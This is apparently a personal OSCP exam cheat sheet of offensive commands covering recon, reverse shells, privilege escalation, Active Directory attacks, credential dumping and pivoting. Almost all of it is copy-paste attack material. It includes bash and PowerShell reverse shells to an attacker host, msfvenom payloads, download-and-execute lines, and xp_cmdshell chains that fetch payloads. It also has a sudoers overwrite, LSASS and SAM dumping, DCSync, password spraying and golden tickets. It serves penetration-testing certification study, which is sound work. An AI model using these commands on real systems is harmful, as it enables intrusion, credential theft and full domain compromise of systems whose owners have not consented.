# OSCP All-Phases Command Cheat Sheet (from your practice notes)

Consolidated, exam-ready command reference distilled from your Linux/Windows/AD vault. Copy-paste with placeholders `<IP>`, `<KALI>`, `<USER>`, `<PASS>`, `<NTHASH>`, `<DOMAIN>`, `<DC_IP>`, `<INTERNAL_CIDR>`.

---

## 0) Fast Recon and Triage

```bash
# full TCP scan in background (start FIRST, on every IP, in parallel)
sudo nmap -sV -p- --min-rate 5000 -oN nmap/<IP>-full.txt <IP>

# focused script + version on hits
sudo nmap -sC -sV -p <PORTS> -oN nmap/<IP>-scripts.txt <IP>

# UDP top 50 (don't forget — SNMP wins boxes)
sudo nmap -sU --top-ports 50 -oN nmap/<IP>-udp.txt <IP>
```

```bash
# web content discovery (start once, run on every web port)
ffuf -u http://<IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -t 80
feroxbuster -u http://<IP>:<PORT> -s 200 -t 200
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt -x php,txt,html,asp,aspx

# vhost brute (when server has Host-based routing)
ffuf -u http://<IP> -H "Host: FUZZ.<DOMAIN>" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -fs <FILTER_SIZE>
```

---

## 1) Shell Stabilization and File Transfer

### Linux

```bash
# upgrade tty (3 steps)
python3 -c "import pty;pty.spawn('/bin/bash')"
# Ctrl-Z
stty raw -echo; fg
export TERM=xterm; export SHELL=bash

# host files
python3 -m http.server 80
sudo python3 -m http.server 443

# pull files from victim
wget http://<KALI>/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh
curl -o /tmp/linpeas.sh http://<KALI>/linpeas.sh
```

### Windows

```powershell
# download files
powershell -c "wget http://<KALI>:8000/nc.exe -OutFile C:\Windows\Temp\nc.exe"
certutil -urlcache -f http://<KALI>/nc.exe nc.exe
iwr http://<KALI>/winPEAS.exe -o winPEAS.exe

# in-memory load
IEX(New-Object Net.WebClient).DownloadString('http://<KALI>/PowerUp.ps1')

# evil-winrm built-in upload
upload /home/kali/Tools/PrintSpoofer64.exe
upload /home/kali/Tools/nc64.exe
download C:\windows.old\Windows\System32\SAM
download C:\windows.old\Windows\System32\SYSTEM
```

### Common reverse shells

```bash
# bash
bash -i >& /dev/tcp/<KALI>/4444 0>&1

# powershell one-liner (base64 if needed)
powershell -nop -c "$client=New-Object System.Net.Sockets.TCPClient('<KALI>',4444);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1 | Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# msfvenom (offline payloads)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f msi  -o shell.msi
msfvenom -p linux/x64/shell_reverse_tcp  LHOST=<KALI> LPORT=4444 -f elf  -o shell.elf

# catch
rlwrap nc -nlvp 4444
```

### Upload bypass (you've used this in PG)

```bash
# .htaccess to map novel extension to PHP
echo "AddType application/x-httpd-php .dork" > .htaccess
mv shell.php shell.dork

# magic-byte / GIF89a; double-extension; case sensitivity
echo "GIF89a"; cat shell.php
mv shell.php shell.php.jpg
```

---

## 2) Linux PrivEsc (most used)

### Core enum (10-cmd routine)

```bash
id
whoami
hostname
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
crontab -l; ls -la /etc/cron*
ps aux | grep root
groups
```

### SUID and sudo abuse (GTFOBins)

```bash
# generic SUID
/usr/bin/find . -exec /bin/sh -p \; -quit
bash -p
nmap --interactive  # then !sh

# sudo
sudo vim -c ':!/bin/sh'
sudo python -c 'import os; os.system("/bin/sh")'
sudo bash
sudo -u root /usr/bin/awk 'BEGIN {system("/bin/sh")}'
```

### Credential hunting and reuse

```bash
grep -R -i "pass" /var/www /opt /etc 2>/dev/null
grep -RinE "password|passwd|secret|token|api[_-]?key" /var/www 2>/dev/null
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
cat /var/www/html/config.php /var/www/.env 2>/dev/null
cat /opt/*/config* 2>/dev/null
ls -la /home/*; cat /home/*/.ssh/id_rsa 2>/dev/null

# try the leaked creds
su root
su <user>
ssh root@localhost
ssh <user>@<IP> -i id_rsa
```

### Cron, PATH, capabilities, services

```bash
# cron writable target
echo 'bash -i >& /dev/tcp/<KALI>/4444 0>&1' >> /path/to/writable/script.sh

# PATH hijack
echo "/bin/bash" > /tmp/ls; chmod +x /tmp/ls; export PATH=/tmp:$PATH

# cap_setuid
getcap -r / 2>/dev/null
python -c 'import os; os.setuid(0); os.system("/bin/bash")'
perl -e 'use POSIX (setuid); POSIX::setuid(0); exec "/bin/sh";'

# writable service binary
systemctl list-units --type=service
ps aux | grep -v '\['
```

### Tar wildcard (from your Charlie box)

```bash
# in the directory cron'd as: tar -zxf … *
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=sh shell.sh'
echo "echo 'youruser ALL=(root) NOPASSWD: ALL' > /etc/sudoers" > shell.sh
chmod +x shell.sh
# wait for cron, then: sudo su -
```

### Kernel / NFS / Docker-LXD fallbacks

```bash
uname -a
searchsploit linux kernel <version>

# DirtyPipe (CVE-2022-0847) — your Kiero box
git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits
chmod 777 compile.sh && ./compile.sh && ./exploit-1

# NFS
showmount -e <IP>
sudo mount -o rw,vers=2 <IP>:/share /mnt/nfs
# craft SUID bash on attacker (as root): cp /bin/bash bash; chown root:root bash; chmod +s bash; cp bash /mnt/nfs/

# Docker / LXD
groups
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# lxd: import alpine image, mount / as rootfs
```

### JDWP (your Berlin box)

```bash
# expose victim debug port to Kali
ssh -f -N -R 8000:localhost:8000 kali@<KALI>
python2 46501.py -t 127.0.0.1 -p 8000 --cmd 'busybox nc <KALI> 9999 -e sh'
```

---

## 3) Windows PrivEsc (most used)

### Core enum routine

```cmd
whoami
whoami /priv
whoami /groups
systeminfo
hostname
net user
net localgroup administrators
sc query
wmic service get name,displayname,pathname,startmode | findstr /v /i "C:\Windows"
schtasks /query /fo LIST /v
```

```powershell
Get-Service | Where-Object {$_.Status -eq 'Running'}
Get-LocalUser
Get-LocalGroupMember Administrators
```

### The "Big-3" first checks (solves many boxes alone)

```cmd
:: AlwaysInstallElevated — must be 0x1 in BOTH hives
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\\Windows" | findstr /i /v """

:: Token privileges
whoami /priv
```

### SeImpersonate / Potato path (your AD-MS01 default)

```cmd
:: confirm Spooler running
tasklist /svc | findstr /i spool
```

```powershell
ps | findstr spoolsv
```

```cmd
PrintSpoofer64.exe -i -c "cmd /c cmd.exe"
PrintSpoofer64.exe -c "nc64.exe <KALI> 9999 -e powershell"
SigmaPotato.exe "nc64.exe <KALI> 9999 -e cmd.exe"
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -t * -c "{CLSID}"
GodPotato-NET4.exe -cmd "cmd /c whoami"
```

### AlwaysInstallElevated (full chain)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=4444 -f msi -o shell.msi
```

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\shell.msi
```

### Weak service perms / unquoted service path

```cmd
accesschk.exe -accepteula -uwcqv "Authenticated Users" *
accesschk.exe -accepteula -uwcqv "Users" *
sc qc <service>
icacls "C:\Path\To\service.exe"

:: replace binary path on weak-perm service
sc config <service> binPath= "C:\Windows\Temp\shell.exe"
sc stop <service>; sc start <service>

:: unquoted: drop payload in the gap (e.g., C:\Program.exe for "C:\Program Files\Some App\app.exe")
copy shell.exe C:\Program.exe
```

### PowerUp / WinPEAS (always run if available)

```powershell
. .\PowerUp.ps1
Invoke-AllChecks
```

```cmd
winPEAS.exe quiet domain
```

### Cred hunting and dump

```cmd
dir /s /b *pass* *.kdbx *.config *.xml *.ini 2>nul
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Unattend\Unattend.xml
type C:\inetpub\wwwroot\web.config
findstr /SIM /C:"pass" *.ini *.cfg *.xml *.txt *.config
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

:: PuTTY saved sessions (your Hermes box win)
reg query "HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions" /s
```

```cmd
:: SAM/SYSTEM dump (needs admin or SeBackupPrivilege)
reg save HKLM\SAM C:\Windows\Temp\sam.save
reg save HKLM\SYSTEM C:\Windows\Temp\system.save
reg save HKLM\SECURITY C:\Windows\Temp\security.save
```

```powershell
:: PowerShell history — your Lab C win
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
(Get-PSReadlineOption).HistorySavePath

:: windows.old goldmine — your Lab A win
dir C:\windows.old\Windows\System32\config\
```

### RDP after creds

```bash
xfreerdp3 /u:<USER> /p:'<PASS>' /v:<IP> /dynamic-resolution +clipboard /cert:ignore
xfreerdp3 /u:<USER> /pth:<NTHASH> /v:<IP> /cert:ignore
```

---

## 4) AD Enumeration and Initial Access

### SMB / LDAP / Kerberos discovery

```bash
enum4linux -a <IP>
enum4linux-ng -A <IP>
smbclient -L //<IP> -N
smbmap -H <IP>
nxc smb <IP> -u '' -p ''                      # null
nxc smb <IP> -u 'guest' -p ''                 # guest
nxc smb <IP> --shares -u '' -p ''
impacket-lookupsid anonymous@<IP>
ldapsearch -x -H ldap://<IP> -b "DC=<DOMAIN>,DC=<TLD>"
```

### Username and roast paths

```bash
# username enum (no creds needed if 88 open)
kerbrute userenum -d <DOMAIN> --dc <DC_IP> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -t 100

# AS-REP roast (no creds)
impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <DC_IP> -format hashcat -outputfile asrep.hash

# Kerberoast (need any domain creds)
impacket-GetUserSPNs -request -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>' -outputfile spn.hash
impacket-GetUserSPNs -request -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>' -k -no-pass

# crack
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt --quiet     # AS-REP
hashcat -m 13100 spn.hash   /usr/share/wordlists/rockyou.txt --quiet     # Kerberoast
hashcat -m 1000  ntlm.hash  /usr/share/wordlists/rockyou.txt --quiet     # NTLM
hashcat -m 5600  netntlmv2.hash /usr/share/wordlists/rockyou.txt --quiet # NTLMv2
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

### Shares and creds reuse

```bash
smbclient //<IP>/<SHARE> -U '<USER>%<PASS>'
smbclient \\\\<IP>\\sysvol -U <DOMAIN>/<USER>
mount -t cifs //<IP>/<SHARE> /mnt/share -o username=<USER>,password=<PASS>

# search shares for creds
nxc smb <IP> -u <USER> -p <PASS> -M spider_plus -o EXCLUDE_EXTS=ico,lnk EXCLUDE_DIRS=Windows
```

### WinRM and MSSQL footholds

```bash
# WinRM (your AD-default initial access)
evil-winrm -i <IP> -u <USER> -p '<PASS>'
evil-winrm -i <IP> -u <USER> -H <NTHASH>
nxc winrm <IP> -u <USER> -p <PASS>
nxc winrm <IP> -u <USER> -H <NTHASH>

# MSSQL
impacket-mssqlclient '<DOMAIN>/<USER>':'<PASS>'@<IP> -windows-auth
impacket-mssqlclient -hashes :<NTHASH> '<DOMAIN>/<USER>'@<IP> -windows-auth
impacket-mssqlclient -k -no-pass '<HOSTNAME>'    # after kinit / KRB5CCNAME
```

### MSSQL xp_cmdshell sequence (your Lab B chain)

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
EXEC xp_cmdshell 'powershell -c "curl.exe http://<KALI>/PrintSpoofer64.exe -o C:\Users\Public\PrintSpoofer64.exe"';
EXEC xp_cmdshell 'powershell -c "curl.exe http://<KALI>/nc64.exe -o C:\Users\Public\nc64.exe"';
EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer64.exe -c "C:\Users\Public\nc64.exe <KALI> 9999 -e powershell"';

-- impersonation enum
SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id=b.principal_id WHERE a.permission_name='IMPERSONATE';
EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER;
```

---

## 5) AD PrivEsc, Lateral, and Cred Expansion

### BloodHound + domain enum

```bash
bloodhound-python -u <USER> -p '<PASS>' -d <DOMAIN> -c all --zip -ns <DC_IP>
ldapdomaindump -u '<DOMAIN>\\<USER>' -p '<PASS>' <DC_IP>

# nxc multi-purpose
nxc smb <IP> -u <USER> -p <PASS> --users
nxc smb <IP> -u <USER> -p <PASS> --groups
nxc smb <IP> -u <USER> -p <PASS> --shares
nxc smb <IP> -u <USER> -p <PASS> --pass-pol
nxc smb <IP> -u <USER> -p <PASS> --loggedon-users
```

### Spraying and lateral movement (your AD muscle memory)

```bash
# password spray a list of users with one password
nxc smb <DC_IP> -u users.txt -p '<PASS>' --continue-on-success

# hash spray everyone against everyone
nxc winrm <IP1> <IP2> -u users.txt -H hashes.txt -t 100 --continue-on-success
nxc smb   <IP1> <IP2> -u users.txt -p passwords.txt --continue-on-success
nxc winrm <IP> -u users.txt -H hashes.txt --local-auth --continue-on-success

# remote exec
impacket-psexec  <DOMAIN>/<USER>:'<PASS>'@<IP>
impacket-wmiexec <DOMAIN>/<USER>:'<PASS>'@<IP>
impacket-psexec  -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-smbexec <DOMAIN>/<USER>:'<PASS>'@<IP>
impacket-atexec  <DOMAIN>/<USER>:'<PASS>'@<IP> 'whoami'
```

### LSASS / SAM dump (the triad)

```bash
# 1) lsassy via nxc — fastest, run first when you have admin SMB
nxc smb <IP> -u <USER> -p '<PASS>' -M lsassy
nxc smb <IP> -u <USER> -p '<PASS>' --local-auth -M lsassy

# 2) secretsdump — remote SAM + LSA + DCSync if rights
impacket-secretsdump <DOMAIN>/<USER>:'<PASS>'@<IP>
impacket-secretsdump -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-secretsdump <DOMAIN>/<USER>:'<PASS>'@<DC_IP> -just-dc          # DCSync
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL                # offline
impacket-secretsdump -sam SAM -system SYSTEM LOCAL                      # offline (windows.old loot)
```

```powershell
# 3) mimikatz on target after SYSTEM
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
lsadump::secrets
lsadump::dcsync /domain:<DOMAIN> /user:<DOMAIN>\krbtgt
```

### ACL abuse (ForceChangePassword / GenericAll / AddMember)

```bash
# reset target user's password
impacket-changepasswd <DOMAIN>/<USER>:'<PASS>'@<DC_IP> -newpass 'Newpass123!' -reset -altuser <DOMAIN>/<USER>
net rpc password <TARGET> 'Newpass123!' -U <DOMAIN>/<USER>%'<PASS>' -S <DC_IP>

# add yourself to a group
net rpc group addmem "Domain Admins" <USER> -U <DOMAIN>/<ADMIN>%'<PASS>' -S <DC_IP>

# DCSync with replication rights
impacket-secretsdump <DOMAIN>/<USER>:'<PASS>'@<DC_IP> -just-dc-user <DOMAIN>/krbtgt
```

### RBCD / Resource-Based Constrained Delegation

```bash
sudo python3 rbcd.py -dc-ip <DC_IP> -t <TARGET_DC> -f 'ATTACK' -hashes :<NTHASH> <DOMAIN>\\<USER>
impacket-getST -spn cifs/<TARGET_DC> -impersonate Administrator -dc-ip <DC_IP> '<DOMAIN>/ATTACK$':'Pass'
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_DC>
```

### Silver/Golden ticket (rare but here for completeness)

```bash
impacket-ticketer -nthash <NTHASH> -domain-sid <SID> -domain <DOMAIN> -spn MSSQL/<HOST> -user-id 500 Administrator
impacket-ticketer -nthash <KRBTGT_HASH> -domain-sid <SID> -domain <DOMAIN> Administrator
```

```cmd
net group "Domain Admins" <USER> /add /domain
```

---

## 6) Pivoting (Ligolo-ng) — your AD-set requirement

### Setup (memorize this exact sequence)

```bash
# attacker (Kali) — once per boot
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo sysctl -w net.ipv4.ip_forward=1   # CRITICAL — without this, traffic dies silently

# start proxy
sudo ./proxy -selfcert
```

```powershell
# victim — push agent.exe with certutil/curl, then:
.\agent.exe -connect <KALI>:11601 -ignore-cert
```

```text
# in proxy console
session
1
autoroute
# if autoroute miss, list victim ifaces and add manually
ifconfig
```

```bash
# manual route on attacker if autoroute fails
sudo ip route add 10.10.x.0/24 dev ligolo
ip route | grep ligolo
```

### Listener for reverse shells back through tunnel

```text
listener_add --addr 0.0.0.0:9999 --to 127.0.0.1:9999
listener_list
listener_del --id 0
```

### Scanning rules through the tunnel

```bash
# ALWAYS -sT and -Pn through ligolo. Never -sS, never masscan.
nmap -sT -Pn -n --open -p 21,22,80,135,139,389,445,1433,3389,5985,5986,5432 10.10.x.0/24
nmap -sT -Pn -p- --min-rate 1500 -n --open 10.10.x.5
```

### Chisel fallback

```bash
# attacker
chisel server -p 8000 --reverse
# victim
./chisel client <KALI>:8000 R:socks
# kali
proxychains -q nmap -sT -Pn <INTERNAL>
```

### Quick SSH port forwards

```bash
ssh -L 9000:127.0.0.1:80 user@<IP>     # local: 127.0.0.1:9000 -> victim:80
ssh -R 8000:localhost:8000 kali@<KALI> # reverse: expose victim:8000 to Kali
ssh -D 1080 user@<IP>                   # SOCKS5 over SSH
```

---

## 7) Cred Cracking

```bash
# NTLM (1000), NetNTLMv2 (5600), Kerberoast TGS (13100), AS-REP (18200)
hashcat -m 1000  hash.txt /usr/share/wordlists/rockyou.txt --quiet
hashcat -m 5600  hash.txt /usr/share/wordlists/rockyou.txt --quiet
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt --quiet
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt --quiet

# rules
hashcat -m 1000 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# zip / 7z / pdf / ssh / kdbx
zip2john secret.zip > zip.hash; john --wordlist=rockyou.txt zip.hash
7z2john secret.7z > 7z.hash;     john --wordlist=rockyou.txt 7z.hash
ssh2john id_rsa > rsa.hash;      john --wordlist=rockyou.txt rsa.hash
keepass2john file.kdbx > kdbx.hash; john --wordlist=rockyou.txt kdbx.hash

# online lookup (when offline cracking is too slow on simple MD5)
# https://hashes.com/en/decrypt/hash    (your Lab C trick)
```

---

## 8) Web — High-Yield Snippets

```bash
# .git exposure (your Crystal box)
wget -r --no-parent http://<IP>/.git/
git -C <local_clone> log --oneline
git -C <local_clone> show <commit>

# anon FTP → metadata harvest (your Charlie box)
wget -m ftp://anonymous:anonymous@<IP>/
exiftool *.pdf | grep -i author

# LFI quick wins
curl "http://<IP>/page.php?file=../../../../etc/passwd"
curl "http://<IP>/page.php?file=php://filter/convert.base64-encode/resource=index"

# SQLi quick start
sqlmap -u 'http://<IP>/page.php?id=1' --batch --dbs
sqlmap -u 'http://<IP>/login' --data "user=a&pass=b" --batch --dbs --risk=3 --level=5

# upload bypass (your PG note)
echo "AddType application/x-httpd-php .dork" > .htaccess
# also try: shell.php.jpg, shell.phtml, shell.phar, content-type swap
```

---

## 9) Quick Exam Routines (copy-paste blocks)

### Linux 10-command routine

```bash
id
uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
grep -R "pass" /var/www /opt /etc 2>/dev/null
crontab -l
ls -la /etc/cron*
ps aux | grep root
groups
```

### Windows quick routine

```cmd
whoami
whoami /priv
systeminfo
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
wmic service get name,pathname,startmode
sc query
schtasks /query /fo LIST /v
dir /s /b *pass* 2>nul
type C:\Windows\Panther\Unattend.xml 2>nul
reg query "HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions" /s
type C:\Users\%USERNAME%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
dir C:\windows.old\Windows\System32\config\
winPEAS.exe quiet
```

### AD opening routine (you have given creds)

```bash
# 1) test creds
nxc smb <DC_IP> -u <USER> -p '<PASS>'
nxc winrm <MS01_IP> -u <USER> -p '<PASS>'

# 2) WinRM in
evil-winrm -i <MS01_IP> -u <USER> -p '<PASS>'

# 3) inside MS01
whoami /priv
ps | findstr spoolsv
upload PrintSpoofer64.exe; upload nc64.exe
.\PrintSpoofer64.exe -c "nc64.exe <KALI> 9999 -e powershell"
# in SYSTEM shell:
net localgroup Administrators <USER> /add

# 4) triad dump (run all three, every time)
nxc smb <MS01_IP> -u <USER> -p '<PASS>' -M lsassy
impacket-secretsdump <DOMAIN>/<USER>:'<PASS>'@<MS01_IP>
.\mimikatz.exe   # privilege::debug; sekurlsa::logonpasswords

# 5) check the goldmines
type C:\Users\<USER>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
dir C:\windows.old\Windows\System32\config\

# 6) Kerberoast the moment you have any domain user
impacket-GetUserSPNs -request -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'

# 7) Ligolo up; route 10.10.x.0/24
sudo sysctl -w net.ipv4.ip_forward=1
sudo ./proxy -selfcert
# (autoroute or manual: sudo ip route add 10.10.x.0/24 dev ligolo)

# 8) internal scan + spray
nmap -sT -Pn -n --open -p 80,135,139,389,445,1433,3389,5985,5986 10.10.x.0/24
nxc winrm 10.10.x.140 10.10.x.142 -u users.txt -H hashes.txt -t 100 --continue-on-success
```

---

## 10) One-line reflexes (memorize)

```text
UDP 161 open?  → hydra SNMP → snmpwalk -c public IP NET-SNMP-EXTEND-MIB::nsExtendObjects
FTP open?      → anonymous → exiftool PDFs → user-as-pass hydra
.git on web?   → wget -r /.git/ → git log → git show <commit>
SMB open?      → enum4linux-ng -A → nxc smb -u '' -p '' --shares
Kerberos open? → kerbrute → GetNPUsers (no-pass) → spray
Win shell?     → winPEAS → PSReadLine + windows.old + putty registry + unattend.xml
Lin shell?     → linpeas → sudo -l + SUID + getcap + cron + cred grep
SeImpersonate? → PrintSpoofer / SigmaPotato / GodPotato (all interchangeable)
AlwaysInstall? → msfvenom MSI → msiexec /quiet /qn /i shell.msi
Zip files?     → zip2john → john → extract → grep -i password
MSSQL creds?   → mssqlclient -windows-auth → enable xp_cmdshell → curl payload → potato
Got NTLM?      → nxc/evil-winrm -H spray everywhere with --continue-on-success
Domain admin?  → secretsdump -just-dc → krbtgt → game over
Need pivot?    → ligolo: sysctl ip_forward=1 → autoroute or ip route add → nmap -sT -Pn
Stuck?         → 30-sec stop → rotate machine OR replay creds OR pivot. Pick ONE.
```

---

## 11) Proof-collection one-liner per host

```bash
# Linux
id; hostname; ip a | grep inet; cat /root/proof.txt 2>/dev/null || cat /home/*/local.txt
```

```cmd
:: Windows
whoami & hostname & ipconfig /all | findstr IPv4 & type C:\Users\Administrator\Desktop\proof.txt 2>nul & type C:\Users\*\Desktop\local.txt 2>nul
```

Screenshot the whole window. Filename: `<host>_<flag>.png`. Done.
